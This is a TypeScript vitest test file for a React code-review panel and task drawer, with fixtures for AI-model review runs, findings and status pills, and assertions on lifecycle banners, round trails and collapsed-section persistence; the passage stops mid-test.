import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { ProjectChatModel, ProjectChatStatus } from "../../../../shared/contracts/project-chat";
import type {
  ReviewSettings,
  TaskReviewRun,
  TaskReviewSnapshot,
  TaskReviewStreamEvent,
} from "../../../../shared/contracts/review";
import { sentReviewHeader } from "../../../../shared/review-recommendation.js";
import * as httpTransport from "../transport/http";
import * as previewTransport from "../transport/preview";
import * as reviewTransport from "../transport/review";
import * as chatClient from "./chatClient";
import { drafts } from "./chatShared";
import { TestDocument, TestNode, findAll, findOne, findOptional, installTestDom } from "./testDom";
import { ProjectChat, TaskDetailsDrawer, mergeComposerInsert } from "./ProjectChat";
import {
  TaskReviewPanel,
  applyReviewStreamEvent,
  buildRoundTrail,
  describeFindingsPill,
  describeReviewLifecycle,
  describeReviewRounds,
  reviewEvidence,
  describeReviewStatus,
  detectNoNewCommits,
  detectReviewDeadlock,
  formatFindingsForTask,
  formatTargetedFixForTask,
  summaryFromSnapshot,
  mergeReviewSnapshot,
  type LiveReview,
} from "./TaskReviewPanel";
import { recommendForTask } from "./reviewRecommendation";
function byTestId(root: TestNode, id: string): TestNode {
  return findOne(root, (n) => n.getAttribute("data-testid") === id);
}

function byTestIdOptional(root: TestNode, id: string): TestNode | undefined {
  return findOptional(root, (n) => n.getAttribute("data-testid") === id);
}

function click(node: TestNode) {
  act(() => {
    node.dispatchEvent(new Event("click", { bubbles: true, cancelable: true }));
  });
}

function setCheckbox(node: TestNode, checked: boolean) {
  act(() => {
    node.checked = checked;
    node.dispatchEvent(new Event("click", { bubbles: true, cancelable: true }));
    node.dispatchEvent(new Event("change", { bubbles: true }));
  });
}

function setSelectValue(node: TestNode, value: string) {
  act(() => {
    node.value = value;
    node.dispatchEvent(new Event("change", { bubbles: true }));
  });
}

function setTextareaValue(node: TestNode, value: string) {
  node.value = value;
  fireReactProp(node, "onChange", { target: node, currentTarget: node });
}

function submitForm(form: TestNode) {
  fireReactProp(form, "onSubmit", { target: form, currentTarget: form, preventDefault() {}, stopPropagation() {} });
}

async function flush(ticks = 6) {
  for (let i = 0; i < ticks; i++) {
    await act(async () => {
      await Promise.resolve();
    });
  }
}

/* ------------------------------------------------------------------ */
/*  NDJSON stream controller for tests                                 */
/* ------------------------------------------------------------------ */

function createNdjsonStream() {
  const encoder = new TextEncoder();
  let controller!: ReadableStreamDefaultController<Uint8Array>;
  const stream = new ReadableStream<Uint8Array>({
    start(ctrl) {
      controller = ctrl;
    },
  });
  return {
    response: new Response(stream, {
      status: 200,
      headers: { "content-type": "application/x-ndjson" },
    }),
    push(event: TaskReviewStreamEvent | Record<string, unknown>) {
      controller.enqueue(encoder.encode(JSON.stringify(event) + "\n"));
    },
    close() {
      try { controller.close(); } catch { /* already closed */ }
    },
  };
}

/* ------------------------------------------------------------------ */
/*  Fixtures                                                           */
/* ------------------------------------------------------------------ */

const SAMPLE_MODELS: ProjectChatModel[] = [
  { id: "claude:claude-opus-5-5", label: "Claude · Opus 5.5" },
  { id: "codex:gpt-6.2-sol", label: "Codex · GPT-6.2 Sol" },
  { id: "antigravity:gemini-4-neon-high", label: "Antigravity · Gemini 4 Neon (High)" },
];

const DEFAULT_SETTINGS: ReviewSettings = {
  rankedModels: ["codex:gpt-6.2-sol", "claude:claude-opus-5-5"],
  excludeAuthorProvider: true,
  verifyUiByDefault: true,
  instructions: "",
};

function makeTask(overrides: Partial<chatClient.ChatSessionSummary> = {}): chatClient.ChatSessionSummary {
  return {
    id: "sess-1",
    title: "Add review tab",
    model: "claude:claude-opus-5-5",
    provider: "claude",
    kind: "task",
    branch: "task/add-review-tab",
    folder: "C:/Dev/.meridian-tasks/meridian/add-review-tab",
    running: false,
    commits: 2,
    pr: null,
    landed: false,
    lastCommitModel: "claude:claude-opus-5-5",
    latestReview: null,
    createdAt: "2026-12-08T10:00:00Z",
    updatedAt: "2026-12-08T10:05:00Z",
    ...overrides,
  };
}

function makeSnapshot(overrides: Partial<TaskReviewSnapshot> = {}): TaskReviewSnapshot {
  return {
    latest: null,
    history: [],
    suggestedModel: "codex:gpt-6.2-sol",
    authorModel: "claude:claude-opus-5-5",
    headSha: "abcdef1234567890",
    uiFilesTouched: true,
    stale: false,
    ...overrides,
  };
}

function makeRun(overrides: Partial<TaskReviewRun> = {}): TaskReviewRun {
  return {
    id: "rev-1",
    commitSha: "abcdef1234567890",
    model: "codex:gpt-6.2-sol",
    authorModel: "claude:claude-opus-5-5",
    status: "completed",
    verdict: "changes_requested",
    summary: "Found two issues in the drawer tab handling.",
    findings: [
      {
        severity: "blocker",
        file: "apps/ui/src/chat/ProjectChat.tsx",
        line: 42,
        title: "Missing abort cleanup",
        detail: "Abort the NDJSON stream when switching tasks.",
      },
      {
        severity: "nit",
        file: "apps/ui/src/chat/taskReviewPanel.css",
        title: "Use token for border",
        detail: "Prefer var(--panel-border) for consistency.",
      },
    ],
    uiVerified: true,
    uiChecks: ["PR and Review tabs switch cleanly", "Zero console errors"],
    screenshots: [
      {
        name: "01-review-tab.png",
        caption: "Review tab rendered",
        mediaType: "image/png",
        base64: "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=",
      },
    ],
    messages: [
      { id: "t1", role: "tool", title: "Read: apps/ui/src/chat/ProjectChat.tsx", text: "file contents", status: "completed" },
      { id: "a1", role: "assistant", text: "Reviewing the diff now.", model: "codex:gpt-6.2-sol" },
    ],
    startedAt: "2026-12-08T10:06:00Z",
    finishedAt: "2026-12-08T10:07:00Z",
    ...overrides,
  };
}

function makeStatus(taskOverrides: Partial<NonNullable<ProjectChatStatus["task"]>> | null = {}): ProjectChatStatus {
  return {
    project: {
      key: "meridian",
      folder: "C:/Dev/Meridian",
      branch: "main",
      uncommitted: [],
      uncommittedCount: 0,
      leftBehind: [],
    },
    task: taskOverrides === null ? null : {
      id: "sess-1",
      title: "Add review tab",
      branch: "task/add-review-tab",
      folder: "C:/Dev/.meridian-tasks/meridian/add-review-tab",
      landed: false,
      pr: null,
      commits: [{ sha: "abcdef1", subject: "Add review tab" }],
      changedFiles: [{ status: "M", path: "apps/ui/src/chat/ProjectChat.tsx" }],
      uncommitted: [],
      ...taskOverrides,
    },
  };
}

/* ------------------------------------------------------------------ */
/*  Test harness lifecycle                                             */
/* ------------------------------------------------------------------ */

let doc: TestDocument;
let container: TestNode;
let root: Root | null = null;
const storageMap = new Map<string, string>();

beforeEach(() => {
  // The rail's preview control reads its own status; keep it off the stubbed review stream.
  vi.spyOn(previewTransport, "fetchTaskPreview").mockResolvedValue({ state: "stopped", url: null, port: null, command: null, commandSource: null, startedAt: null, detail: null, log: "" });
  storageMap.clear();
  ({ doc, container } = installTestDom(storageMap));
});

afterEach(async () => {
  if (root) {
    act(() => root?.unmount());
    root = null;
  }
  await flush(2);
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
});

function mount(element: React.ReactElement) {
  root = createRoot(container as unknown as Element);
  act(() => {
    root!.render(element);
  });
}

/* ------------------------------------------------------------------ */
/*  Pure helper unit tests                                             */
/* ------------------------------------------------------------------ */

describe("TaskReviewPanel helpers", () => {
  it("describes all review summary states for badges and pills", () => {
    expect(describeReviewStatus(null)).toBeNull();
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "running", verdict: null, findingCount: 0, round: 1, stale: false, finishedAt: null,
    })).toMatchObject({ kind: "running", pillLabel: "Reviewing · Round 1", shortLabel: "Reviewing · R1" });
    expect(describeReviewStatus({
      id: "r2", commitSha: "bbb", model: "codex:x", status: "running", verdict: null, findingCount: 0, round: 2, stale: false, finishedAt: null,
    })).toMatchObject({ kind: "running", pillLabel: "Re-reviewing · Round 2", shortLabel: "Re-reviewing · R2" });
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "completed", verdict: "approve", findingCount: 0, blockerCount: 0, warningCount: 0, round: 1, stale: false, finishedAt: "t",
    })).toMatchObject({ kind: "approved", pillLabel: "Approved · Round 1", shortLabel: "Approved" });
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "completed", verdict: "changes_requested", findingCount: 2, blockerCount: 1, warningCount: 1, round: 1, stale: false, finishedAt: "t",
    })).toMatchObject({ kind: "issues", pillLabel: "Reviewed · 1 blocker · 1 warning", shortLabel: "1 blocker", severity: "blocker" });
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "completed", verdict: "changes_requested", findingCount: 2, blockerCount: 0, warningCount: 2, round: 1, stale: false, finishedAt: "t",
    })).toMatchObject({ kind: "warnings", pillLabel: "Reviewed · 2 warnings", shortLabel: "2 warnings" });
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "completed", verdict: "changes_requested", findingCount: 1, blockerCount: 1, warningCount: 0, round: 1, stale: false, finishedAt: "t", sentBackAt: "2026-12-08T10:10:00Z",
    })).toMatchObject({ kind: "sent_back", pillLabel: "Sent back to task", shortLabel: "Sent back" });
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "completed", verdict: "comment", findingCount: 0, blockerCount: 0, warningCount: 0, round: 1, stale: false, finishedAt: "t",
    })).toMatchObject({ kind: "comment", pillLabel: "Reviewed · Comment" });
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "completed", verdict: "approve", findingCount: 0, round: 1, stale: true, finishedAt: "t",
    })).toMatchObject({ kind: "stale", pillLabel: "New commits since Round 1", shortLabel: "Review updates" });
    // Out of date at the commit it covered: there are no new commits to name.
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", headSha: "aaa", model: "codex:x", status: "completed", verdict: "approve", findingCount: 0, round: 1, stale: true, finishedAt: "t",
    })).toMatchObject({ kind: "stale", pillLabel: "The review no longer covers this task", shortLabel: "Review again" });
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "completed", verdict: "changes_requested", findingCount: 1, round: 1, stale: true, finishedAt: "t", sentBackAt: "2026-12-08T10:10:00Z",
    })).toMatchObject({ kind: "fixes_ready", pillLabel: "Fixes ready", shortLabel: "Fixes ready" });
    // Finding #5: while task is actively running on a stale commit after send-back, status stays sent_back (matches lifecycle banner)
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "completed", verdict: "changes_requested", findingCount: 1, round: 1, stale: true, finishedAt: "t", sentBackAt: "2026-12-08T10:10:00Z",
    }, { taskRunning: true })).toMatchObject({ kind: "sent_back", pillLabel: "Sent back · working on fixes…", shortLabel: "Sent back" });
    // Finding #3: pre-existing uncommitted files before a finished task turn do NOT trigger fixes_ready
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "completed", verdict: "changes_requested", findingCount: 1, round: 1, stale: false, finishedAt: "t", sentBackAt: "2026-12-08T10:10:00Z",
    }, { hasUncommitted: true, repliedAfterSendBack: false })).toMatchObject({ kind: "sent_back" });
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "completed", verdict: "changes_requested", findingCount: 1, round: 1, stale: false, finishedAt: "t", sentBackAt: "2026-12-08T10:10:00Z",
    }, { hasUncommitted: true, repliedAfterSendBack: true })).toMatchObject({ kind: "fixes_ready" });
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "failed", verdict: null, findingCount: 0, stale: false, finishedAt: "t",
    })).toMatchObject({ kind: "failed", pillLabel: "Review failed", shortLabel: "Failed" });
    expect(describeReviewStatus({
      id: "r1", commitSha: "aaa", model: "codex:x", status: "canceled", verdict: null, findingCount: 0, stale: false, finishedAt: "t",
    })).toMatchObject({ kind: "canceled", pillLabel: "Review canceled", shortLabel: "Canceled" });
  });

  it("colors findings pill strictly by highest actionable severity and excludes nits", () => {
    // Blocker (+ nit) => RED (danger), nit excluded from count
    expect(describeFindingsPill([
      { severity: "blocker", title: "Crash", detail: "Fix null" },
      { severity: "nit", title: "Style", detail: "Rename" },
    ])).toEqual({
      tone: "danger",
      count: 1,
      blockerCount: 1,
      warningCount: 0,
      label: "1 blocker",
    });

    // Blocker + warning + nit => RED (danger), count = 2 (blocker + warning, nit excluded)
    expect(describeFindingsPill([
      { severity: "blocker", title: "Crash", detail: "Fix null" },
      { severity: "warning", title: "Retry", detail: "Add retry" },
      { severity: "nit", title: "Style", detail: "Rename" },
    ])).toEqual({
      tone: "danger",
      count: 2,
      blockerCount: 1,
      warningCount: 1,
      label: "1 blocker · 1 warning",
    });

    // Warning-only (+ nit) => YELLOW/AMBER (warn), NEVER red, nit excluded
    expect(describeFindingsPill([
      { severity: "warning", title: "Retry", detail: "Add retry" },
      { severity: "warning", title: "Edge case", detail: "Check empty" },
      { severity: "nit", title: "Style", detail: "Rename" },
    ])).toEqual({
      tone: "warn",
      count: 2,
      blockerCount: 0,
      warningCount: 2,
      label: "2 warnings",
    });

    // Nit-only => NO findings pill at all
    expect(describeFindingsPill([
      { severity: "nit", title: "Style", detail: "Rename" },
      { severity: "nit", title: "Spacing", detail: "Trim" },
    ])).toBeNull();
    expect(describeFindingsPill([])).toBeNull();
  });

  it("builds lifecycle states and compact round trail across review rounds", () => {
    const r1Running = makeRun({ id: "r1", status: "running", verdict: null, findings: [], commitSha: "b95258d1111" });
    expect(describeReviewLifecycle(makeSnapshot({ latest: r1Running, history: [r1Running] }), false)).toMatchObject({
      stage: "running",
      title: "Reviewing · Round 1",
      commitSha: "b95258d",
    });

    const r1SentBack = makeRun({ id: "r1", commitSha: "b95258d1111", sentBackAt: "2026-12-08T10:10:00Z", sentBackCommit: "b95258d1111" });
    expect(describeReviewLifecycle(makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "b95258d1111", stale: false }), true)).toMatchObject({
      stage: "sent_back",
      title: "Sent back to task — working on fixes…",
    });
    expect(describeReviewLifecycle(makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "b95258d1111", stale: false }), false)).toMatchObject({
      stage: "sent_back",
      detail: "Sent back to task — no new commits yet",
      rerunLabel: "Re-review",
    });
    // Finding #3: pre-existing uncommitted files without a finished task turn stay in sent_back
    expect(describeReviewLifecycle(makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "b95258d1111", stale: false }), { taskRunning: false, hasUncommitted: true, repliedAfterSendBack: false })).toMatchObject({
      stage: "sent_back",
    });
    expect(describeReviewLifecycle(makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "b95258d1111", stale: false }), { taskRunning: false, repliedAfterSendBack: true })).toMatchObject({
      stage: "replied_no_commits",
      title: "Task replied (no new commits)",
      detail: "Check the task reply against the open findings.",
      rerunLabel: "Review updates",
      showRerun: true,
    });
    expect(describeReviewLifecycle(makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "c7778889999", stale: true }), false)).toMatchObject({
      stage: "fixes_ready",
      title: "Fixes ready",
      detail: "Task committed fixes since Round 1 (b95258d → c777888)",
      rerunLabel: "Review fixes",
      showRerun: true,
      superseded: true,
    });
    expect(describeReviewLifecycle(makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "b95258d1111", stale: false }), { taskRunning: false, hasUncommitted: true, repliedAfterSendBack: true })).toMatchObject({
      stage: "fixes_ready",
      title: "Fixes ready",
      rerunLabel: "Review fixes",
      showRerun: true,
      superseded: true,
    });

    // Finding #2: persisted monotonic round numbers survive the 5-run history cap
    const cappedRuns = [6, 5, 4, 3, 2].map((round) =>
      makeRun({ id: `r${round}`, round, status: "completed", verdict: round === 6 ? "approve" : "changes_requested", findings: [], commitSha: `c00000${round}9999` }),
    );
    expect(describeReviewLifecycle(makeSnapshot({ latest: cappedRuns[0]!, history: cappedRuns, headSha: "c0000069999", stale: false }), false)).toMatchObject({
      stage: "approved",
      round: 6,
      title: "Approved · Round 6",
    });
    expect(buildRoundTrail(cappedRuns)).toEqual([
      "R2 Changes requested",
      "R3 Changes requested",
      "R4 Changes requested",
      "R5 Changes requested",
      "R6 Approved",
    ]);

    const r2Running = makeRun({ id: "r2", status: "running", verdict: null, findings: [], commitSha: "c7778889999" });
    expect(describeReviewLifecycle(makeSnapshot({ latest: r2Running, history: [r2Running, r1SentBack], headSha: "c7778889999" }), false)).toMatchObject({
      stage: "running",
      title: "Re-reviewing · Round 2",
      commitSha: "c777888",
    });
    expect(buildRoundTrail([r2Running, r1SentBack])).toEqual([
      "R1 Changes requested",
      "Sent back",
      "R2 Re-reviewing",
    ]);

    const r2Approved = makeRun({ id: "r2", status: "completed", verdict: "approve", findings: [], commitSha: "c7778889999" });
    expect(describeReviewLifecycle(makeSnapshot({ latest: r2Approved, history: [r2Approved, r1SentBack], headSha: "c7778889999", stale: false }), false)).toMatchObject({
      stage: "approved",
      title: "Approved · Round 2",
      detail: "up to date with c777888",
    });
  });

  it("names a conflict check instead of numbering it, and keeps it out of the round cap", () => {
    const blocker = { severity: "blocker" as const, file: "src/cart.ts", line: 9, title: "The task's rounding was dropped in the merge", detail: "Only the base's line is left." };
    const rounds = [1, 2, 3].map((round) => makeRun({
      id: `r${round}`, round, status: "completed", verdict: "approve", findings: [], commitSha: `${round}aa1112223334`,
    })).reverse();
    const head = "ccc9998887776";
    const running = makeRun({ id: "cc", round: 3, kind: "conflict_check", status: "running", verdict: null, findings: [], commitSha: head });
    const approved = makeRun({ ...running, status: "completed", verdict: "approve" });
    const blocked = makeRun({ ...running, status: "completed", verdict: "changes_requested", findings: [blocker] });
    const snapshot = (run: TaskReviewRun, extra: Partial<TaskReviewSnapshot> = {}) =>
      makeSnapshot({ latest: run, history: [run, ...rounds], headSha: head, stale: false, ...extra });

    expect(describeReviewLifecycle(snapshot(running), false)).toMatchObject({ stage: "running", title: "Checking the conflict resolution" });
    expect(describeReviewLifecycle(snapshot(approved), false)).toMatchObject({ stage: "approved", title: "Approved · Conflict check" });
    expect(describeReviewLifecycle(snapshot(blocked), false)).toMatchObject({ stage: "changes_requested", title: "Changes requested · Conflict check" });
    expect(describeReviewLifecycle(snapshot(approved, { stale: true, headSha: "ddd0001112223" }), false))
      .toMatchObject({ title: "New commits since the conflict check" });
    expect(describeReviewLifecycle(snapshot(approved, { stale: true, headSha: approved.commitSha }), false)).toMatchObject({
      stage: "ready_to_rereview", title: "The review no longer covers this task", nextCommitSha: null, showRerun: true, rerunLabel: "Review again",
      detail: "It was compared with something other than what this task merges into. Review it again before merging.",
    });
    expect(buildRoundTrail([approved, ...rounds])).toEqual(["R1 Approved", "R2 Approved", "R3 Approved", "Conflict check Approved"]);
    expect(buildRoundTrail([running, ...rounds]).at(-1)).toBe("Conflict check Running");

    // The compact summary carries the kind, and the pill reads the same.
    const summary = summaryFromSnapshot(snapshot(approved))!;
    expect(summary).toMatchObject({ kind: "conflict_check", round: 3, verdict: "approve" });
    expect(describeReviewStatus(summary)).toMatchObject({ kind: "approved", pillLabel: "Approved · Conflict check" });
    expect(describeReviewStatus(summaryFromSnapshot(snapshot(running)))).toMatchObject({ pillLabel: "Checking the conflict resolution" });

    // Round 3 with a blocker is a decision. The same blocker from a conflict check after round 3 is sent back.
    expect(reviewEvidence(snapshot(blocked)).decision).toBeUndefined();
    const ordinary = makeRun({ ...blocked, id: "r4", round: 4, kind: undefined });
    expect(reviewEvidence(makeSnapshot({ latest: ordinary, history: [ordinary, ...rounds], headSha: head })).decision).toBe("cap");
    expect(describeReviewRounds([blocked, ...rounds])).toMatchObject({
      latestRound: { kind: "conflict_check", round: 3, headline: "1 new blocker" },
      earlierRounds: ["Round 3 · Approved", "Round 2 · Approved"],
    });
    // Once it is the earlier run, it is named in the round list too.
    const fixed = makeRun({ id: "r4", round: 4, status: "completed", verdict: "approve", findings: [], commitSha: "eee4445556667" });
    expect(describeReviewRounds([fixed, blocked, ...rounds])?.earlierRounds[0]).toBe("Conflict check · 1 blocker, fixed");
  });

  it("formats actionable findings for composer handoff", () => {
    const formatted = formatFindingsForTask(makeRun());
    expect(formatted).toContain("Changes requested");
    expect(formatted).toContain("abcdef1");
    expect(formatted).toContain("Summary: Found two issues in the drawer tab handling.");
    expect(formatted).toContain("1. [BLOCKER] (apps/ui/src/chat/ProjectChat.tsx:42) Missing abort cleanup");
    expect(formatted).toContain("Abort the NDJSON stream when switching tasks.");
    expect(formatted).not.toContain("[NIT]");
    expect(formatted).not.toContain("Use token for border");
  });

  it("applies NDJSON stream message append/replace and status transitions", () => {
    const runningRun = makeRun({ status: "running", verdict: null, summary: "", findings: [], messages: [] });
    let snap = applyReviewStreamEvent(null, {
      type: "snapshot",
      snapshot: makeSnapshot({ latest: runningRun, history: [runningRun] }),
    });
    snap = applyReviewStreamEvent(snap, {
      type: "message",
      reviewId: "rev-1",
      mode: "append",
      message: { id: "m1", role: "assistant", text: "Hello " },
    });
    snap = applyReviewStreamEvent(snap, {
      type: "message",
      reviewId: "rev-1",
      mode: "append",
      message: { id: "m1", role: "assistant", text: "world" },
    });
    expect(snap?.latest?.messages[0]?.text).toBe("Hello world");

    snap = applyReviewStreamEvent(snap, {
      type: "message",
      reviewId: "rev-1",
      mode: "replace",
      message: { id: "m1", role: "assistant", text: "Final text" },
    });
    expect(snap?.latest?.messages[0]?.text).toBe("Final text");

    const completed = makeRun({ status: "completed", verdict: "approve", findings: [] });
    snap = applyReviewStreamEvent(snap, {
      type: "status",
      reviewId: "rev-1",
      status: "completed",
      run: completed,
    });
    expect(snap?.latest?.status).toBe("completed");
    expect(snap?.latest?.verdict).toBe("approve");
  });
});

/* ------------------------------------------------------------------ */
/*  TaskDetailsDrawer stacked sections, resize & advisory pill tests   */
/* ------------------------------------------------------------------ */

function fireReactProp(node: TestNode, propName: string, event: Record<string, unknown>) {
  const reactKey = Object.keys(node).find((name) => name.startsWith("__reactProps$"));
  if (!reactKey) throw new Error(`Missing React props on ${node.tagName}`);
  const handler = (node as unknown as Record<string, Record<string, (e: unknown) => void>>)[reactKey]?.[propName];
  if (!handler) throw new Error(`Missing handler ${propName} on ${node.tagName}`);
  act(() => {
    handler({
      target: node,
      currentTarget: node,
      preventDefault() {},
      stopPropagation() {},
      ...event,
    });
  });
}

describe("TaskDetailsDrawer stacked sections and advisory pill", () => {
  it("renders Pull Request and Review as separate stacked sections (no tab bar) and expands/focuses Review on advisory pill click", async () => {
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus());
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot({ latest: makeRun(), history: [makeRun()] }));
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    const task = makeTask({
      commits: 2,
      latestReview: {
        id: "rev-1",
        commitSha: "abcdef1234567890",
        model: "codex:gpt-6.2-sol",
        status: "completed",
        verdict: "changes_requested",
        findingCount: 2,
        stale: false,
        finishedAt: "2026-12-08T10:07:00Z",
      },
    });

    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={task}
        models={SAMPLE_MODELS}
        signalKey="2::0:0:0:0"
        onClose={() => {}}
      />,
    );
    await flush();

    // No top-level PR | Review tab bar
    expect(findAll(container, (n) => n.getAttribute("role") === "tab")).toHaveLength(0);
    expect(findAll(container, (n) => n.getAttribute("role") === "tablist")).toHaveLength(0);

    // Both Pull Request and Review sections are rendered and expanded simultaneously
    const prSection = byTestId(container, "right-rail-section-pr");
    const reviewSection = byTestId(container, "right-rail-section-review");
    expect(prSection.getAttribute("data-collapsed")).toBe("false");
    expect(reviewSection.getAttribute("data-collapsed")).toBe("false");
    expect(byTestId(container, "task-review-panel")).toBeDefined();

    // Advisory pill appears in Pull Request section (1 blocker; nit excluded!) and Ship & Merge stays enabled (never blocked!)
    const pill = byTestId(container, "pr-review-pill");
    expect(pill.textContent).toContain("Reviewed · 1 blocker");
    expect(pill.getAttribute("data-state")).toBe("issues");
    const shipBtn = findOne(container, (n) => n.tagName === "BUTTON" && n.textContent === "Ship & Merge");
    expect(shipBtn.disabled).toBe(false);

    // Collapse Review section independently (body stays mounted but hidden so review state & stream survive)
    const reviewToggle = byTestId(container, "right-rail-toggle-review");
    const reviewBody = byTestId(container, "right-rail-body-review");
    click(reviewToggle);
    await flush();
    expect(reviewSection.getAttribute("data-collapsed")).toBe("true");
    expect(reviewBody.hasAttribute("hidden")).toBe(true);
    expect(byTestIdOptional(container, "right-rail-splitter-pr-review")).toBeUndefined();

    // Clicking the advisory pill in PR expands Review, scrolls to it, focuses it, and highlights it
    click(pill);
    await flush();
    expect(reviewSection.getAttribute("data-collapsed")).toBe("false");
    expect(reviewBody.hasAttribute("hidden")).toBe(false);
    expect(byTestId(container, "task-review-panel")).toBeDefined();
    expect(reviewSection.scrolledIntoView).toBe(true);
    expect(reviewToggle.focused).toBe(true);
    expect(reviewSection.getAttribute("data-highlighted")).toBe("true");
    stream.close();
  });

  it("gives an advisory approval one amber message and both choices without a competing recommendation", async () => {
    const approvedWithNits = makeRun({
      id: "rev-2",
      verdict: "approve",
      summary: "Approved with minor non-blocking notes.",
      findings: [
        { severity: "warning", title: "Minor edge case", detail: "Optional follow-up." },
        { severity: "nit", title: "Naming nit", detail: "Optional rename." },
      ],
    });
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus());
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: approvedWithNits, history: [approvedWithNits] }),
    );
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    const task = makeTask({
      commits: 2,
      latestReview: {
        id: "rev-2",
        commitSha: "abcdef1234567890",
        model: "codex:gpt-6.2-sol",
        status: "completed",
        verdict: "approve",
        findingCount: 1,
        stale: false,
        finishedAt: "2026-12-08T10:07:00Z",
      },
    });

    const insert = vi.fn();
    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={task}
        onInsertComposerText={insert}
        models={SAMPLE_MODELS}
        signalKey="2::0:0:0:0"
        onClose={() => {}}
      />,
    );
    await flush();

    const reviewSection = byTestId(container, "right-rail-section-review");
    const indicator = findOne(reviewSection, (n) => (n.getAttribute("class") ?? "").includes("project-chat-section-review-indicator"));
    expect(indicator.getAttribute("data-state")).toBe("advisory");
    expect(indicator.getAttribute("title")).toBe("Approved · 1 warning");
    const dot = findOne(indicator, (n) => (n.getAttribute("class") ?? "").includes("project-chat-section-review-dot"));
    expect(dot.getAttribute("data-state")).toBe("advisory");

    const pill = byTestId(container, "pr-review-pill");
    expect(pill.getAttribute("data-state")).toBe("advisory");
    expect(pill.textContent).toContain("Approved · 1 warning");
    const banner = byTestId(container, "review-lifecycle-banner");
    expect(banner.getAttribute("data-tone")).toBe("warn");
    expect(banner.textContent).toContain("Approved with 1 advisory warning");
    expect(banner.textContent).toContain("Minor edge case");
    expect(byTestId(banner, "review-advisory-ship").textContent).toBe("Ship & Merge");
    // The card at the top names the same step once, and holds the only highlighted button; the banner's
    // own button is that step, drawn plain.
    const answer = byTestId(container, "task-answer");
    expect(answer.getAttribute("data-step")).toBe("ship_merge");
    expect(findAll(container, (n) => (n.getAttribute("class") ?? "").split(" ").includes("project-chat-pr-primary")).map((n) => [n.getAttribute("data-testid"), n.textContent]))
      .toEqual([["task-answer-primary", "Ship & Merge"]]);
    expect(byTestId(banner, "review-advisory-ship").getAttribute("class")).toBe("project-chat-pill-btn");
    expect(container.textContent).not.toContain("Recommended:");
    const send = byTestId(banner, "review-lifecycle-send-back-btn");
    expect(send.textContent).toBe("Send warnings to task");
    click(send);
    expect(insert).toHaveBeenCalledWith(expect.stringContaining("Minor edge case"), "rev-2");
    expect(banner.getAttribute("data-stage")).toBe("advisory");
    const sent = { ...approvedWithNits, revision: 2, sentBackAt: "2026-12-08T10:08:00Z" };
    await act(async () => {
      stream.push({ type: "snapshot", snapshot: makeSnapshot({ latest: sent, history: [sent] }) });
    });
    await flush();
    expect(byTestId(container, "review-lifecycle-banner").getAttribute("data-stage")).toBe("approved");
    expect(byTestIdOptional(container, "review-lifecycle-send-back-btn")).toBeUndefined();
    expect(byTestId(container, "task-answer-primary").textContent).toBe("Ship & Merge");
    stream.close();
  });

  it("persists independent collapse/expand state in localStorage across remounts", async () => {
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus());
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot());
    const stream1 = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream1.response);

    const task = makeTask({ commits: 1 });
    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={task}
        models={SAMPLE_MODELS}
        signalKey="1::0:0:0:0"
        onClose={() => {}}
      />,
    );
    await flush();

    // Collapse Pull Request while keeping Review open
    click(byTestId(container, "right-rail-toggle-pr"));
    await flush();
    expect(byTestId(container, "right-rail-section-pr").getAttribute("data-collapsed")).toBe("true");
    expect(byTestId(container, "right-rail-section-review").getAttribute("data-collapsed")).toBe("false");

    const stored = JSON.parse(storageMap.get("meridian.rightPanelSections") ?? "{}") as {
      collapsed?: Record<string, boolean>;
    };
